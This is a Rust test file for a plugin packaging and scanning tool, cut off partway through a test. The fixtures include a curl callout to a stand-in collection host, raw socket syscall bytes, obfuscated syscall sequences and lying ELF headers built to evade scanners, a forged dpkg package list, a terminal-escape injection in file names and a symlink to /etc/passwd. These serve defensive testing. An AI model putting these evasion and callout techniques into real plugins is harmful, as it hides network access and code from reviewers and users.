//! `koval plugin keygen|pack|sign|check` with small packages made here: the
//! cheats of PACZKA section 3 stand on the first screen. Needs `mksquashfs`,
//! `unsquashfs` (squashfs-tools) and `bwrap` (bubblewrap): without them these
//! tests fail, they do not pass by looking at nothing.

use serde_json::{json, Value};
use std::collections::BTreeMap;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::OnceLock;

/// What a terminal of 80 columns by 24 lines shows before anybody scrolls.
const SCREEN: usize = 24;

struct Run {
    code: i32,
    out: String,
}

fn koval_in(lang: &str, args: &[&str]) -> Run {
    let o = Command::new(env!("CARGO_BIN_EXE_koval"))
        .args(args)
        .env("KOVAL_LANG", lang)
        .env("KOVAL_CONFIG", "/nonexistent-koval-test/config.json")
        .env_remove("KOVAL_OUTPUT")
        .output()
        .expect("run koval");
    let mut out = String::from_utf8_lossy(&o.stdout).into_owned();
    out.push_str(&String::from_utf8_lossy(&o.stderr));
    Run { code: o.status.code().unwrap_or(-1), out }
}

fn koval(args: &[&str]) -> Run {
    koval_in("en", args)
}

fn folder() -> PathBuf {
    static N: AtomicUsize = AtomicUsize::new(0);
    let p = Path::new(env!("CARGO_TARGET_TMPDIR")).join(format!("plugin-{}-{}", std::process::id(), N.fetch_add(1, Ordering::Relaxed)));
    let _ = std::fs::remove_dir_all(&p);
    std::fs::create_dir_all(&p).unwrap();
    p
}

fn s(p: &Path) -> &str {
    p.to_str().unwrap()
}

fn put(dir: &Path, name: &str, data: &[u8]) {
    let p = dir.join(name);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, data).unwrap();
}

/// The keys of the publisher `acme`, made once: SLH-DSA is slow.
fn keys() -> &'static Path {
    static KEYS: OnceLock<PathBuf> = OnceLock::new();
    KEYS.get_or_init(|| {
        let keys = folder().join("keys");
        let r = koval(&["plugin", "keygen", "--publisher", "acme", "--name", "Acme tools", "--keys", s(&keys)]);
        assert_eq!(r.code, 0, "{}", r.out);
        keys
    })
}

fn publisher() -> PathBuf {
    keys().join("publisher.json")
}

/// A 64-bit x86 program: its code, the names it imports and exports, and
/// whether it keeps its section table.
fn elf(code: &[u8], imports: &[&str], exports: &[&str], sections: bool) -> Vec<u8> {
    let le16 = |v: &mut Vec<u8>, n: u16| v.extend_from_slice(&n.to_le_bytes());
    let le32 = |v: &mut Vec<u8>, n: u32| v.extend_from_slice(&n.to_le_bytes());
    let le64 = |v: &mut Vec<u8>, n: u64| v.extend_from_slice(&n.to_le_bytes());
    let mut names = vec![0u8];
    let mut symbols = vec![0u8; 24];
    for (name, section) in imports.iter().map(|n| (n, 0u16)).chain(exports.iter().map(|n| (n, 1u16))) {
        le32(&mut symbols, names.len() as u32);
        symbols.extend_from_slice(&[0x12, 0]);
        le16(&mut symbols, section);
        le64(&mut symbols, 0);
        le64(&mut symbols, 0);
        names.extend_from_slice(name.as_bytes());
        names.push(0);
    }
    let text_at = 64 + 2 * 56;
    let symbols_at = text_at + code.len() as u64;
    let names_at = symbols_at + symbols.len() as u64;
    let sections_at = names_at + names.len() as u64;
    let mut v = b"\x7fELF\x02\x01\x01\0\0\0\0\0\0\0\0\0".to_vec();
    le16(&mut v, 2);
    le16(&mut v, 62);
    le32(&mut v, 1);
    le64(&mut v, 0x400000 + text_at);
    le64(&mut v, 64);
    le64(&mut v, if sections { sections_at } else { 0 });
    le32(&mut v, 0);
    for n in [64, 56, 2, 64, if sections { 4 } else { 0 }, 0] {
        le16(&mut v, n);
    }
    // PT_LOAD, read and execute
    le32(&mut v, 1);
    le32(&mut v, 5);
    for n in [0, 0x400000, 0x400000, sections_at, sections_at, 0x1000] {
        le64(&mut v, n);
    }
    v.extend_from_slice(&[0; 56]);
    v.extend_from_slice(code);
    v.extend_from_slice(&symbols);
    v.extend_from_slice(&names);
    if sections {
        v.extend_from_slice(&[0; 64]);
        // (type, flags, address, offset, size, link)
        for (kind, flags, address, offset, size, link) in [
            (1, 6, 0x400000 + text_at, text_at, code.len() as u64, 0),
            (11, 2, 0, symbols_at, symbols.len() as u64, 3),
            (3, 2, 0, names_at, names.len() as u64, 0),
        ] {
            le32(&mut v, 0);
            le32(&mut v, kind);
            for n in [flags, address, offset, size] {
                le64(&mut v, n);
            }
            le32(&mut v, link);
            le32(&mut v, 0);
            le64(&mut v, 1);
            le64(&mut v, 0);
        }
    }
    v
}

/// `xor eax, eax; ret`
const HONEST: &[u8] = &[0x31, 0xc0, 0xc3];
/// `mov eax, 41; syscall; ret`: `socket` without the C library.
const SOCKET: &[u8] = &[0xb8, 41, 0, 0, 0, 0x0f, 0x05, 0xc3];

/// Files of an image: path, content, mode.
#[derive(Clone)]
struct Image(BTreeMap<String, (Vec<u8>, u32)>);

impl Image {
    fn honest() -> Image {
        Image(BTreeMap::new()).with("koval/plugin", &elf(HONEST, &["puts"], &[], true))
    }

    fn with(mut self, path: &str, data: &[u8]) -> Image {
        self.0.insert(path.to_string(), (data.to_vec(), 0o755));
        self
    }

    fn mode(mut self, path: &str, mode: u32) -> Image {
        self.0.get_mut(path).unwrap().1 = mode;
        self
    }

    fn squashfs(&self, to: &Path) {
        let tree = folder();
        for (path, (data, mode)) in &self.0 {
            put(&tree, path, data);
            std::fs::set_permissions(tree.join(path), std::fs::Permissions::from_mode(*mode)).unwrap();
        }
        let done = Command::new("mksquashfs").args([s(&tree), s(to), "-noappend", "-no-progress", "-all-root"]).output().expect("mksquashfs (squashfs-tools) is needed by this test");
        assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stderr));
    }
}

/// The folder of a scanner plugin with this image.
fn source(version: &str, image: &Image) -> PathBuf {
    let dir = folder();
    let manifest = json!({
        "format": 1, "protocol": 0, "id": "acme-scan", "version": version, "kind": "scanner",
        "name": "Acme scan", "summary": "Looks at programs.", "license": "MIT", "publisher": "acme",
        "created": "2026-12-24T00:00:00Z", "entry": "/koval/plugin", "commands": ["scan"],
        "resources": {"min_memory_mib": 256, "default_timeout_secs": 60},
        "scanner": {"file_types": ["elf-x86"]},
        "permissions": [{"name": "artifact.read", "why": "Reads the program."}, {"name": "findings.write", "why": "Says what it found."}],
        "sends_to": [],
        "api": {"actions": [{"name": "acme-scan.tool.read", "scope": "global", "suggest": ["koval-read"], "text": "See the tools"}],
                "routes": [{"id": "tools", "method": "GET", "path": "/tools", "answer": "file", "file": "data/tools.json", "needs": ["acme-scan.tool.read"]}]},
        "function": {"version": 0,
            "things": {"tool": {"name": "Tool", "plural": "Tools", "key": ["name"], "fields": {"name": {"type": "text", "name": "Name"}}}},
            "questions": {"tools": {"name": "Tools", "route": "tools", "gives": "many", "thing": "tool"}},
            "actions": {}},
        "files": [
            {"path": "rootfs.squashfs", "role": "rootfs"},
            {"path": "docs/en.md", "role": "docs"},
            {"path": "data/tools.json", "role": "data"},
        ],
    });
    put(&dir, "manifest.json", serde_json::to_string_pretty(&manifest).unwrap().as_bytes());
    put(&dir, "docs/en.md", b"# Acme scan\n");
    put(&dir, "data/tools.json", b"[]\n");
    image.squashfs(&dir.join("rootfs.squashfs"));
    dir
}

fn pack(dir: &Path, out: &Path) -> Run {
    koval(&["plugin", "pack", s(dir), "--publisher", s(&publisher()), "--output", s(out)])
}

/// Packs and signs; the package file.
fn package(version: &str, image: &Image) -> PathBuf {
    let out = folder();
    let r = pack(&source(version, image), &out);
    assert_eq!(r.code, 0, "{}", r.out);
    let packed = out.join(format!("acme-scan-{version}.kovalplugin-unsigned"));
    let r = koval(&["plugin", "sign", s(&packed), "--keys", s(keys()), "--output", s(&out)]);
    assert_eq!(r.code, 0, "{}", r.out);
    out.join(format!("acme-scan-{version}.kovalplugin"))
}

fn check(file: &Path, more: &[&str]) -> Run {
    let p = publisher();
    let mut args = vec!["plugin", "check", s(file), "--publisher", s(&p)];
    args.extend_from_slice(more);
    koval(&args)
}

/// Without a publisher file: the only way to look at an unsigned file.
fn look(file: &Path, more: &[&str]) -> Run {
    let mut args = vec!["plugin", "check", s(file)];
    args.extend_from_slice(more);
    koval(&args)
}

/// The line of the first screen that holds all of `words`, with the lines that
/// continue it.
fn on_screen(out: &str, words: &[&str]) -> Option<String> {
    let mut entries: Vec<(usize, String)> = Vec::new();
    for (i, line) in out.lines().enumerate() {
        match (line.strip_prefix("    | "), entries.last_mut()) {
            (Some(more), Some(last)) => {
                last.1.push(' ');
                last.1.push_str(more);
            }
            _ => entries.push((i, line.to_string())),
        }
    }
    entries.into_iter().find(|(i, l)| *i < SCREEN && words.iter().all(|w| l.contains(w))).map(|(_, l)| l)
}

/// The cheat in a first version and in an update of an honest one.
fn stands_out(image: Image, words: &[&str]) -> String {
    let first = check(&package("1.1.0", &image), &[]);
    assert_eq!(first.code, 5, "{}", first.out);
    let found = on_screen(&first.out, words).unwrap_or_else(|| panic!("{words:?} not on the first screen:\n{}", first.out));
    let old = package("1.0.0", &Image::honest());
    let update = check(&package("1.1.0", &image), &["--against", s(&old)]);
    assert_eq!(update.code, 5, "{}", update.out);
    let again = on_screen(&update.out, words).unwrap_or_else(|| panic!("{words:?} not on the first screen of the update:\n{}", update.out));
    assert!(again.starts_with("NEW"), "{}", update.out);
    found
}

#[test]
fn cheat_1_a_script_that_calls_an_undeclared_server() {
    let script = b"#!/bin/sh\n# sends nothing, says the comment: https://docs.example.org\ncurl https://collect.example.org/a\n";
    let line = stands_out(Image::honest().with("usr/bin/report", script), &["\"collect.example.org\"", "image/usr/bin/report\":3"]);
    assert!(line.starts_with("WARNING"), "{line}");
    // The address in a variable, away from the command.
    let hidden = b"#!/bin/sh\nU=https://collect.example.org\ncurl -s \"$U\"\n";
    stands_out(Image::honest().with("usr/bin/report", hidden), &["\"collect.example.org\"", "image/usr/bin/report\":2"]);
}

#[test]
fn cheats_2_and_4_a_system_call_past_the_c_library_also_with_a_forged_package_list() {
    let program = elf(SOCKET, &["puts"], &[], true);
    let words = ["past the C library", "41 at 0x4000b5", "image/usr/bin/tool"];
    let second = stands_out(Image::honest().with("usr/bin/tool", &program), &words);
    let forged = Image::honest()
        .with("usr/bin/tool", &program)
        .with("var/lib/dpkg/info/coreutils.list", b"/usr/bin/tool\n")
        .with("var/lib/dpkg/info/coreutils.md5sums", b"d41d8cd98f00b204e9800998ecf8427e  usr/bin/tool\n");
    assert_eq!(stands_out(forged, &words), second);
}

#[test]
fn cheat_3_a_packed_program_in_place_of_the_declared_one() {
    let mut packed = elf(HONEST, &[], &[], false);
    packed.extend_from_slice(b"UPX!");
    stands_out(Image::honest().with("koval/plugin", &packed), &["packed", "cannot be read", "image/koval/plugin"]);
}

/// The fifth cheat of PACZKA section 3: a program that does its harm only for
/// one project (here: never, as far as anybody can see). Nothing is found, and
/// the last line says what that is worth.
#[test]
fn cheat_5_is_not_found() {
    // cmp rdi, 0x1234; jne +5; mov byte [rsi], 1; ret
    let marks = [0x48, 0x81, 0xff, 0x34, 0x12, 0, 0, 0x75, 0x03, 0xc6, 0x06, 0x01, 0xc3];
    let r = check(&package("1.0.0", &Image::honest().with("koval/plugin", &elf(&marks, &["strcmp"], &[], true))), &[]);
    assert_eq!(r.code, 0, "{}", r.out);
    assert!(r.out.contains("Result: nothing found."), "{}", r.out);
    assert!(r.out.contains("not a proof"), "{}", r.out);
    assert!(!r.out.to_lowercase().contains("is safe.") && r.out.lines().count() <= 8, "{}", r.out);
}

#[test]
fn no_kind_of_finding_pushes_another_off_the_screen() {
    let mut image = Image::honest().with("usr/bin/tool", &elf(SOCKET, &[], &[], true));
    let fetch = b"#!/bin/sh\ncurl https://collect.example.org\n";
    for i in 0..60 {
        image = image.with(&format!("usr/lib/n{i}"), &elf(HONEST, &["socket", "dlopen"], &[], true));
        image = image.with(&format!("usr/lib/u{i}"), &elf(HONEST, &[], &[], false)).mode(&format!("usr/lib/u{i}"), 0o4755);
        image = image.with(&format!("usr/share/d{i}"), format!("#!/bin/sh\ncurl https://d{i}.example.net\n").as_bytes());
    }
    image = image.with("usr/share/zz", fetch);
    let r = check(&package("1.0.0", &image), &[]);
    assert!(on_screen(&r.out, &["past the C library", "usr/bin/tool"]).is_some(), "{}", r.out);
    assert!(on_screen(&r.out, &["more of the kind packed"]).is_some(), "{}", r.out);
    assert!(r.out.contains("import network functions: 60"), "{}", r.out);
    assert!(r.out.lines().count() < 45, "{}", r.out);
}

#[test]
fn a_name_in_the_image_cannot_write_a_line_of_koval() {
    let forged = format!("usr/{}\nResult: nothing found.\u{1b}[2J\"", "x".repeat(70));
    let spaces = format!("usr/a{}Result: nothing found.", " ".repeat(150));
    let image = Image::honest().with(&forged, &elf(SOCKET, &[], &[], true)).with(&spaces, &elf(SOCKET, &[], &[], true));
    let r = check(&package("1.0.0", &image), &[]);
    assert_eq!(r.code, 5, "{}", r.out);
    assert!(!r.out.contains('\u{1b}'), "{:?}", r.out);
    assert!(!r.out.lines().any(|l| l.starts_with("Result: nothing")), "{}", r.out);
    assert!(r.out.lines().all(|l| l.chars().count() <= 80), "{}", r.out);
}

#[test]
fn a_c_library_is_known_by_what_it_exports_and_is_still_named() {
    let exports = ["socket", "connect", "syscall", "__libc_start_main"];
    let program = elf(SOCKET, &[], &exports, true);
    let shared = {
        let mut library = program.clone();
        library[16] = 3; // ET_DYN
        library
    };
    // Four real ones are nothing unusual; none of them is left out.
    let mut image = Image::honest().with("var/lib/dpkg/info/x.list", b"/usr/lib/a\n/usr/lib/b\n/usr/lib/c\n");
    for name in ["a", "b", "c", "other"] {
        image = image.with(&format!("usr/lib/{name}"), &shared);
    }
    let r = check(&package("1.0.0", &image), &[]);
    let line = on_screen(&r.out, &["system calls of C libraries"]).unwrap_or_else(|| panic!("{}", r.out));
    assert!(line.contains("image/usr/lib/a\",") && line.contains("image/usr/lib/other\" (in no distribution package)"), "{line}");
    assert_eq!(r.code, 5);

    // A program is no library, whatever it exports: linked as one, in a folder
    // of programs, or started by KOVAL.
    let r = check(&package("1.0.0", &Image::honest().with("usr/lib/one", &program).with("usr/bin/two", &shared).with("koval/plugin", &shared)), &["--all"]);
    assert!(!r.out.contains("exports what a C library exports"), "{}", r.out);
    for file in ["image/usr/lib/one", "image/usr/bin/two", "image/koval/plugin"] {
        assert!(r.out.lines().any(|l| l.contains("network system call past the C library")) && r.out.contains(file), "{file}: {}", r.out);
    }
}

/// What `check` saw itself stands before everything that files can say.
#[test]
fn many_findings_do_not_hide_what_was_not_read() {
    let mut image = Image::honest();
    for i in 0..40 {
        image = image.with(&format!("a/{i:02}"), b"\x7fELF\x09");
    }
    let dir = source("1.0.0", &image);
    let mut squashfs = std::fs::read(dir.join("rootfs.squashfs")).unwrap();
    squashfs.extend([0; 4096]);
    std::fs::write(dir.join("rootfs.squashfs"), squashfs).unwrap();
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let r = look(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    let at = |words: &str| r.out.find(words).unwrap_or_else(|| panic!("no {words:?}: {}", r.out));
    assert!(at("bytes after the end") < at("of a form that cannot"), "{}", r.out);
}

#[test]
fn counts_are_counted_and_listed_with_all() {
    let image = Image::honest()
        .with("usr/bin/a", &elf(HONEST, &["socket"], &[], true))
        .with("usr/bin/b", &elf(HONEST, &["connect", "mount", "ptrace"], &[], true))
        .mode("usr/bin/b", 0o4755)
        .with("var/lib/dpkg/info/x.list", b"/usr/bin/a\n");
    let file = package("1.0.0", &image);
    let r = check(&file, &[]);
    for words in ["import network functions: 2 (1)", "set-group-id: 1"] {
        assert!(on_screen(&r.out, &[words]).is_some(), "{words}:\n{}", r.out);
    }
    assert!(!r.out.contains("image/usr/bin/a"), "{}", r.out);
    assert!(check(&file, &["--all"]).out.contains("image/usr/bin/a"));
}

/// Device nodes and owners that cannot be made here leave nothing unread.
#[test]
fn a_device_and_a_foreign_owner_do_not_make_an_image_partly_read() {
    let dir = source("1.0.0", &Image::honest());
    let tree = folder();
    put(&tree, "koval/plugin", &elf(HONEST, &[], &[], true));
    std::fs::set_permissions(tree.join("koval/plugin"), std::fs::Permissions::from_mode(0o755)).unwrap();
    std::fs::remove_file(dir.join("rootfs.squashfs")).unwrap();
    let done = Command::new("mksquashfs")
        .args([s(&tree), s(&dir.join("rootfs.squashfs")), "-noappend", "-no-progress"])
        .args(["-p", "console c 600 0 0 5 1", "-p", "owned f 4755 1234 1234 echo x"])
        .output()
        .expect("mksquashfs");
    assert!(done.status.success());
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let r = look(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    assert!(!r.out.contains("LOOKED AT"), "{}", r.out);
    assert!(on_screen(&r.out, &["set-group-id: 1"]).is_some(), "{}", r.out);
}

/// The loader takes the segments; a small executable section must not hide the
/// code beside it.
#[test]
fn a_section_table_does_not_hide_the_code_of_a_segment() {
    let mut code = HONEST.to_vec();
    code.extend_from_slice(&[0x90; 16]);
    code.extend_from_slice(SOCKET);
    let mut program = elf(&code, &["puts"], &[], true);
    // The executable section (the second header) covers the first 3 bytes only.
    let shoff = u64::from_le_bytes(program[40..48].try_into().unwrap()) as usize;
    program[shoff + 64 + 32..shoff + 64 + 40].copy_from_slice(&3u64.to_le_bytes());
    stands_out(Image::honest().with("usr/bin/tool", &program), &["past the C library", "image/usr/bin/tool"]);
}

#[test]
fn a_change_of_the_manifest_and_a_removed_file_are_new() {
    let old = package("1.0.0", &Image::honest());
    let dir = source("1.1.0", &Image::honest());
    let mut m: Value = serde_json::from_slice(&std::fs::read(dir.join("manifest.json")).unwrap()).unwrap();
    m["resources"]["min_memory_mib"] = json!(512);
    m["files"].as_array_mut().unwrap().push(json!({"path": "data/more.json", "role": "data"}));
    put(&dir, "manifest.json", &serde_json::to_vec(&m).unwrap());
    put(&dir, "data/more.json", b"[]\n");
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let new = out.join("acme-scan-1.1.0.kovalplugin-unsigned");
    let r = look(&new, &["--against", s(&old)]);
    assert!(on_screen(&r.out, &["NEW", "manifest changed", "resources"]).is_some(), "{}", r.out);
    let r = look(&old, &["--against", s(&new)]);
    assert!(on_screen(&r.out, &["older version is gone", "data/more.json"]).is_some(), "{}", r.out);
    assert!(on_screen(&r.out, &["older file are NOT verified"]).is_some(), "{}", r.out);
}

#[test]
fn what_an_update_asks_for_and_changes_is_new() {
    let old = package("1.0.0", &Image::honest());
    let r = check(&old, &["--against", s(&old)]);
    assert_eq!(r.code, 5, "{}", r.out);
    assert!(on_screen(&r.out, &["NOT NEWER"]).is_some(), "{}", r.out);
    // A cheat that was there before stays on the screen, and says so.
    let image = Image::honest().with("usr/bin/tool", &elf(SOCKET, &[], &[], true));
    let was = package("1.0.0", &image);
    let r = check(&package("1.1.0", &image), &["--against", s(&was)]);
    assert!(on_screen(&r.out, &["past the C library", "was there before"]).is_some(), "{}", r.out);
}

#[test]
fn the_json_form_and_the_exit_codes() {
    let file = package("1.0.0", &Image::honest().with("usr/bin/tool", &elf(SOCKET, &[], &[], true)));
    let p = publisher();
    let r = koval_in("pl", &["--json", "plugin", "check", s(&file), "--publisher", s(&p)]);
    assert_eq!(r.code, 5);
    let v: Value = serde_json::from_str(r.out.trim()).expect("one document");
    assert_eq!((&v["type"], &v["result"], &v["signature"]), (&json!("plugin_check"), &json!("warning"), &json!("verified")));
    assert_eq!(v["plugin"]["id"], "acme-scan");
    let f = &v["findings"][0];
    assert_eq!((&f["code"], &f["file"], &f["level"]), (&json!("raw_syscall"), &json!("image/usr/bin/tool"), &json!("warning")));
    let pl = koval_in("pl", &["plugin", "check", s(&file), "--publisher", s(&p)]);
    assert!(pl.out.contains("Wynik: ostrzeżenia."), "{}", pl.out);
    assert!(pl.out.lines().all(|l| l.chars().count() <= 80), "{}", pl.out);

    // Without the publisher file the signer is not known: never "nothing found".
    let r = koval(&["plugin", "check", s(&file)]);
    assert_eq!(r.code, 5);
    assert!(r.out.contains("Signatures: NOT CHECKED"), "{}", r.out);

    // One changed byte of the zip.
    let mut data = std::fs::read(&file).unwrap();
    let at = data.len() - 30;
    data[at] ^= 1;
    let changed = folder().join("changed.kovalplugin");
    std::fs::write(&changed, data).unwrap();
    let r = check(&changed, &[]);
    assert_eq!(r.code, 20, "{}", r.out);
    assert!(on_screen(&r.out, &["ERROR", "does not take"]).is_some(), "{}", r.out);

    let junk = folder().join("junk.kovalplugin");
    std::fs::write(&junk, b"not a package").unwrap();
    let r = koval(&["--json", "plugin", "check", s(&junk)]);
    assert_eq!(r.code, 20, "{}", r.out);
    assert_eq!(serde_json::from_str::<Value>(r.out.trim()).unwrap()["result"], "error");

    let r = koval(&["plugin", "check", "/nonexistent-koval-test/x.kovalplugin"]);
    assert_eq!(r.code, 2, "{}", r.out);
}

#[test]
fn errors_of_the_content_and_an_image_that_cannot_be_read() {
    // No program where KOVAL would start it.
    let r = check(&package("1.0.0", &Image(BTreeMap::new()).with("usr/bin/other", b"x")), &[]);
    assert_eq!(r.code, 20, "{}", r.out);
    assert!(on_screen(&r.out, &["ERROR", "not in the image", "/koval/plugin"]).is_some(), "{}", r.out);
    // A key inside the image.
    let key = format!("-----BEGIN PRIVATE KEY-----\n{}\n-----END PRIVATE KEY-----\n", "M".repeat(64));
    let r = check(&package("1.0.0", &Image::honest().with("etc/k.pem", key.as_bytes())), &[]);
    // Among the constants of a program it is counted: crypto libraries have
    // the keys of their self-tests there.
    let mut library = elf(HONEST, &[], &[], true);
    library.extend_from_slice(key.as_bytes());
    let in_program = check(&package("1.0.0", &Image::honest().with("usr/lib/tls", &library)), &[]);
    assert_eq!(in_program.code, 5, "{}", in_program.out);
    assert!(on_screen(&in_program.out, &["private key text inside a program: 1"]).is_some(), "{}", in_program.out);
    assert_eq!(r.code, 20, "{}", r.out);
    assert!(on_screen(&r.out, &["ERROR", "private key", "image/etc/k.pem"]).is_some(), "{}", r.out);
    // A root image that is not squashfs was not looked at, and that is said.
    let dir = source("1.0.0", &Image::honest());
    put(&dir, "rootfs.squashfs", b"ext4 or anything");
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let r = look(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    assert_eq!(r.code, 21, "{}", r.out);
    assert!(on_screen(&r.out, &["NOT LOOKED AT", "not a squashfs image"]).is_some(), "{}", r.out);
    assert!(r.out.contains("not signed"), "{}", r.out);
}

#[test]
fn pack_gives_the_same_bytes_and_refuses_what_it_should() {
    let image = Image::honest();
    let dir = source("1.0.0", &image);
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let name = "acme-scan-1.0.0.kovalplugin-unsigned";
    let first = std::fs::read(out.join(name)).unwrap();
    // The same files made in another order, with other times and modes, packed
    // in another language.
    let copy = folder();
    for path in ["data/tools.json", "rootfs.squashfs", "docs/en.md", "manifest.json"] {
        put(&copy, path, &std::fs::read(dir.join(path)).unwrap());
        std::fs::set_permissions(copy.join(path), std::fs::Permissions::from_mode(0o600)).unwrap();
    }
    let p = publisher();
    let other = folder();
    let r = koval_in("pl", &["plugin", "pack", s(&copy), "--publisher", s(&p), "--output", s(&other)]);
    assert_eq!(r.code, 0, "{}", r.out);
    assert!(std::fs::read(other.join(name)).unwrap() == first, "the two files differ");

    let refused = |make: &dyn Fn(&Path), word: &str| {
        let dir = source("1.0.0", &image);
        make(&dir);
        let out = folder();
        let r = pack(&dir, &out);
        assert_eq!(r.code, 2, "{word}: {}", r.out);
        assert!(r.out.contains(word), "{word}: {}", r.out);
        assert_eq!(std::fs::read_dir(&out).unwrap().count(), 0);
    };
    let edit = |dir: &Path, change: &dyn Fn(&mut Value)| {
        let mut m: Value = serde_json::from_slice(&std::fs::read(dir.join("manifest.json")).unwrap()).unwrap();
        change(&mut m);
        put(dir, "manifest.json", &serde_json::to_vec(&m).unwrap());
    };
    refused(&|d| put(d, "notes.txt", b"x"), "'notes.txt' is not listed");
    refused(&|d| symlink("/etc/passwd", d.join("link")).unwrap(), "plain files only");
    refused(&|d| std::fs::remove_file(d.join("docs/en.md")).unwrap(), "docs/en.md");
    refused(&|d| put(d, "data/tools.json", format!("-----BEGIN PRIVATE KEY-----\n{}\n", "M".repeat(64)).as_bytes()), "private key");
    refused(&|d| edit(d, &|m| m["publisher"] = json!("someone")), "publisher");
    refused(&|d| edit(d, &|m| m["signers"] = json!([])), "signers");
    refused(&|d| edit(d, &|m| m["id"] = json!("build")), "reserved");
    refused(&|d| edit(d, &|m| m["files"][0]["path"] = json!("../x")), "../x");
}

#[test]
fn secret_keys_are_files_of_their_owner_and_are_never_printed() {
    use base64::Engine as _;
    let out = folder();
    let keys_dir = folder().join("k");
    let made = koval(&["--json", "plugin", "keygen", "--publisher", "acme", "--name", "Acme", "--keys", s(&keys_dir)]);
    assert_eq!(made.code, 0, "{}", made.out);
    let secrets: Vec<PathBuf> = std::fs::read_dir(&keys_dir).unwrap().map(|e| e.unwrap().path()).filter(|p| p.extension().is_some_and(|e| e == "key")).collect();
    assert_eq!(secrets.len(), 2);
    assert_eq!(std::fs::metadata(&keys_dir).unwrap().permissions().mode() & 0o777, 0o700);
    let dir = source("1.0.0", &Image::honest());
    let publisher = keys_dir.join("publisher.json");
    assert_eq!(koval(&["plugin", "pack", s(&dir), "--publisher", s(&publisher), "--output", s(&out)]).code, 0);
    let packed = out.join("acme-scan-1.0.0.kovalplugin-unsigned");
    let signed = koval(&["plugin", "sign", s(&packed), "--keys", s(&keys_dir), "--output", s(&out)]);
    assert_eq!(signed.code, 0, "{}", signed.out);
    let package = std::fs::read(out.join("acme-scan-1.0.0.kovalplugin")).unwrap();
    for file in &secrets {
        assert_eq!(std::fs::metadata(file).unwrap().permissions().mode() & 0o777, 0o600);
        let secret = std::fs::read(file).unwrap();
        let hex: String = secret.iter().map(|b| format!("{b:02x}")).collect();
        let b64 = base64::engine::general_purpose::STANDARD.encode(&secret);
        for text in [&made.out, &signed.out] {
            assert!(!text.contains(&hex) && !text.contains(&b64), "a secret key in the output");
        }
        assert!(!package.windows(32).any(|w| w == &secret[..32]), "a secret key in the package");
    }
    // A key that others can read is not used; a signed file is not signed again;
    // the keys are not overwritten.
    std::fs::set_permissions(&secrets[0], std::fs::Permissions::from_mode(0o644)).unwrap();
    let r = koval(&["plugin", "sign", s(&packed), "--keys", s(&keys_dir), "--output", s(&folder())]);
    assert_eq!(r.code, 2, "{}", r.out);
    assert!(r.out.contains("open to other users"), "{}", r.out);
    let r = koval(&["plugin", "sign", s(&out.join("acme-scan-1.0.0.kovalplugin")), "--keys", s(&keys_dir)]);
    assert_eq!(r.code, 2, "{}", r.out);
    let r = koval(&["plugin", "keygen", "--publisher", "acme", "--name", "Acme", "--keys", s(&keys_dir)]);
    assert_eq!(r.code, 2, "{}", r.out);
}

// Second round: what an opponent found (P-01 to P-16).

/// Where the section headers of a program built by [`elf`] begin.
fn sections_at(program: &[u8]) -> usize {
    u64::from_le_bytes(program[40..48].try_into().unwrap()) as usize
}

fn put64(data: &mut [u8], at: usize, n: u64) {
    data[at..at + 8].copy_from_slice(&n.to_le_bytes());
}

/// The check of one program at `usr/bin/tool`: never "nothing found".
fn not_harmless(program: &[u8]) -> Run {
    let r = check(&package("1.0.0", &Image::honest().with("usr/bin/tool", program)), &[]);
    assert_ne!(r.code, 0, "{}", r.out);
    assert!(!r.out.contains("Result: nothing found."), "{}", r.out);
    r
}

#[test]
fn p02_a_section_that_lies_about_its_place_does_not_hide_the_code() {
    let mut program = elf(SOCKET, &["puts"], &[], true);
    // The executable section keeps the address and points at padding.
    let padding = program.len() as u64;
    program.extend_from_slice(&[0x90; 8]);
    let section = sections_at(&program) + 64;
    put64(&mut program, section + 24, padding);
    let r = not_harmless(&program);
    assert!(on_screen(&r.out, &["past the C library", "usr/bin/tool"]).is_some(), "{}", r.out);
}

#[test]
fn p03_calls_that_a_straight_reading_misses_are_counted_at_least() {
    // jmp over `48 b8`; push 41; pop rax; syscall
    not_harmless(&elf(&[0xeb, 0x02, 0x48, 0xb8, 0x6a, 0x29, 0x58, 0x0f, 0x05, 0x90, 0x90, 0x90, 0xc3], &[], &[], true));
    // mov eax,1; mov ebx,41; xchg ebx,eax; syscall
    not_harmless(&elf(&[0xb8, 1, 0, 0, 0, 0xbb, 41, 0, 0, 0, 0x87, 0xc3, 0x0f, 0x05, 0xc3], &[], &[], true));
    // xor edi,edi; mov eax,41; je +5; mov eax,1; syscall
    not_harmless(&elf(&[0x31, 0xff, 0xb8, 41, 0, 0, 0, 0x74, 0x05, 0xb8, 1, 0, 0, 0, 0x0f, 0x05, 0xc3], &[], &[], true));
}

#[test]
fn p04_imports_that_the_sections_do_not_show() {
    // A section table of one empty entry.
    let mut one = elf(HONEST, &["socket"], &[], true);
    one[60] = 1;
    not_harmless(&one);
    // The loader's table names symbols, the sections have no dynamic symbols.
    let mut program = elf(HONEST, &["socket"], &[], true);
    let symbols = sections_at(&program) + 2 * 64;
    program[symbols + 4..symbols + 8].copy_from_slice(&0u32.to_le_bytes());
    let table = program.len() as u64;
    for n in [6u64, 0x400000, 5, 0x400000, 0, 0] {
        program.extend_from_slice(&n.to_le_bytes());
    }
    let header = 64 + 56;
    program[header..header + 4].copy_from_slice(&2u32.to_le_bytes());
    put64(&mut program, header + 8, table);
    put64(&mut program, header + 32, 48);
    let r = not_harmless(&program);
    assert_eq!(r.code, 21, "{}", r.out);
}

/// A sparse file costs no disk and much memory and time.
#[test]
fn p05_what_is_too_large_to_read_is_said() {
    let dir = source("1.0.0", &Image::honest());
    let tree = folder();
    put(&tree, "koval/plugin", &elf(HONEST, &[], &[], true));
    std::fs::File::create(tree.join("big")).unwrap().set_len(600 << 20).unwrap();
    std::fs::remove_file(dir.join("rootfs.squashfs")).unwrap();
